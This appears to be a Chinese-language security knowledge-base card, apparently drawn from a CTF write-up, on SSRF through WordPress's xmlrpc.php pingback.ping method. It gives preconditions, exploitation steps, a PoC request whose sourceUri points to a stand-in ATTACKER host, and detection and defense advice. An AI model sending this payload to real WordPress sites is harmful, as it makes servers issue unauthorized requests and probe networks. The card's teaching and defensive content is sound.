---
id: web-generic-ssrf-wordpress-xmlrpc-pingback-external-address
title: WordPress xmlrpc.php pingback.ping SSRF：私网地址被过滤时改打外部地址，借服务端抓取 sourceUri 完成请求
type: scenario
domain: web
path: web/generic/ssrf
technique: wordpress-xmlrpc-pingback-ssrf-external-address
tags:
- wordpress
- xmlrpc
- pingback
- ssrf
- http-client
- external-address
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1254
  verified_at: '2026-12-14T14:32:15+08:00'
  notes: 已对照原文核对：pingback.ping 结构与私网过滤后改打外部地址的描述一致；原文细节较简，PoC 为按标准结构补全。
url: /docs/web/generic/ssrf/web-generic-ssrf-wordpress-xmlrpc-pingback-external-address/
draft: false
kb_aliases:
- pingback.ping
- xmlrpc.php SSRF
- sourceUri 抓取
- WordPress pingback
- 内网过滤改打外网
- xml-rpc 打外网
---

## 一句话结论

WordPress 默认开启的 `xmlrpc.php` 提供 `pingback.ping` 方法，服务端会请求参数 `sourceUri` 指向的地址来验证其是否链接到 `targetUri`；WordPress 对私网/保留地址做了过滤，因此把 `sourceUri` 指向外部可达地址（攻击者服务器或目标可达的另一主机）即可让服务器发起任意外部请求，原文用它打通了 flag 所在服务。

## 原理

- **pingback 语义**：博客 A 发文链接博客 B 时，A 调 B 的 pingback 接口通知；B 会回访 `sourceUri`，检查其中是否有指向 `targetUri` 的链接。回访动作由服务端 HTTP 客户端发起，URL 来自调用参数。
- **内网过滤**：WordPress 在处理 pingback 时校验 `sourceUri`（协议只允许 http/https、解析后拒绝私网/保留 IP 等），所以直接用 `127.0.0.1`、`169.254.169.254` 或内网段会被拒绝；外部公网地址不受该限制。
- **为什么改打外部地址**：原文环境把容器网卡设为外网地址，作者判断预期利用是通过 xml-rpc 让服务端访问外部地址上的服务（flag 所在），从而完成 SSRF。
- **回显/确认**：pingback 调用会返回 `faultCode`/`faultString` 差异（如目标文章不存在、sourceUri 不可达等）；有可控外部服务器时，直接观察其访问日志即可确认服务端请求。

## 触发条件

- `xmlrpc.php` 可访问且 pingback 方法未禁用（WordPress 默认开启）。
- 站点存在可被 pingback 的文章/页面 URL（`targetUri` 必须是本站在 `wp_posts` 中存在且允许 pingback 的条目）。
- `sourceUri` 指向的外部地址对目标服务器可达，且攻击者可观察该地址的访问。
- 目标服务器出站不受网络层限制。

## 利用步骤

1. 确认 XML-RPC 端点：向 `/xmlrpc.php` POST `system.listMethods`，返回方法列表中含 `pingback.ping`。
2. 选择目标站一篇文章的 URL 作为 `targetUri`。
3. 构造 `methodCall`，`sourceUri` 填外部地址（可带路径/参数携带信息），`targetUri` 填目标站文章 URL。
4. 发送请求并观察外部服务器是否收到来自目标服务器的 GET；按需对多个外部地址/端口重复，做探测。

## PoC

```http
POST /xmlrpc.php HTTP/1.1
Host: target
Content-Type: text/xml

<?xml version="1.0"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param><value><string>http://ATTACKER/</string></value></param>
    <param><value><string>http://TARGET/post-url</string></value></param>
  </params>
</methodCall>
```

原文未给出完整报文，以上为该方法的标准最小结构；原文确认「直接用 xml-rpc 打就 ok」并据此拿到 flag。

## 变体与关联

- 变体：`sourceUri` 可指向外部跳板/重定向服务，由跳板再访问目标侧可达资源；部分 WordPress 版本的过滤规则差异较大，需按版本测试。
- 变体：无回显时用 `faultCode`（如 17/32/33 等）与响应时间差异判断可达性。
- 关联：自定义 XML-RPC 业务方法 URL 参数 SSRF [[web-generic-ssrf-xmlrpc-method-url-param-server-fetch]]（不同点：该卡是业务方法主动抓取 URL，本卡是 WordPress 内置 pingback 方法 + 私网过滤后改打外部地址）。
- 关联：WordPress xmlrpc 的其它滥用（`system.multicall` 批量暴力破解）见 [[pentest-initial-access-wordpress-xmlrpc-multicall-bruteforce]]。
- 边界：pingback 被禁用/过滤外部地址；目标无允许 pingback 的文章；服务器无法出站；`sourceUri` 必须可被目标访问且返回 HTML。

## 检测与防御

- 检测：`xmlrpc.php` 收到 `pingback.ping` 调用且 `sourceUri` 为外部陌生域名；服务器对陌生外部地址的异常出站 HTTP 请求；`targetUri` 指向不存在/不允许 pingback 的条目。
- 防御：禁用不需要的 XML-RPC/pingback（`xmlrpc_enabled` 过滤器、Web 层拦截 `/xmlrpc.php`）；出站流量白名单与代理；对 pingback 来源做限速与校验；把私网过滤扩展到所有出站 HTTP 客户端。
